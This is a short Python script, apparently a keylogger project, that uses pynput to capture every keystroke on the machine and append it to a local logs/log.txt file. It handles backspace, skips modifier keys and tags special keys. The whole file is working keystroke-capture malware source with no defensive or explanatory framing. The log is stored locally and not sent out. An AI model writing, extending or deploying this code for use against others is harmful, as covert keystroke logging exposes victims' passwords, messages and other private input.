from pynput import keyboard
import os

IGNORE = {
    keyboard.Key.shift, 
    keyboard.Key.shift_l, 
    keyboard.Key.shift_r, 
    keyboard.Key.ctrl, 
    keyboard.Key.ctrl_l, 
    keyboard.Key.ctrl_r, 
    keyboard.Key.alt, 
    keyboard.Key.alt_gr,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def get_log_folder():
    global lf
    cd = os.getcwd()
    sd = 'keylogger/logs'
    try:
        os.mkdir(sd)
    except Exception:
        pass
        
    lf = os.path.join(cd, f'{sd}/log.txt')

def handle_backspace(file):
    file.seek(0, 2)
    p = file.tell()

    if p > 0:
        file.seek(p - 1)
        file.truncate()

def handle_special_char(key):
    SPECIAL_KEYS = {
        keyboard.Key.space: ' ',
        keyboard.Key.enter: '\n',
        keyboard.Key.tab: '\t',
        keyboard.Key.esc: ' [ESC] '
    } 

    if key in SPECIAL_KEYS:
        k = SPECIAL_KEYS.get(key, str(key))
    else:
        k = f'[ {key} ]'

    return k

def on_press(key):
    try:
        with open(lf, 'a', encoding='utf-8') as f:
            f.write(key.char)

    except AttributeError:
        with open(lf, 'a', encoding='utf-8') as f:
            if key == keyboard.Key.backspace:
                handle_backspace(f)
            elif key in IGNORE:
                pass
            else:
                f.write(handle_special_char(key))

if __name__ == '__main__':
    get_log_folder()

with keyboard.Listener(on_press=on_press) as l:
    l.join()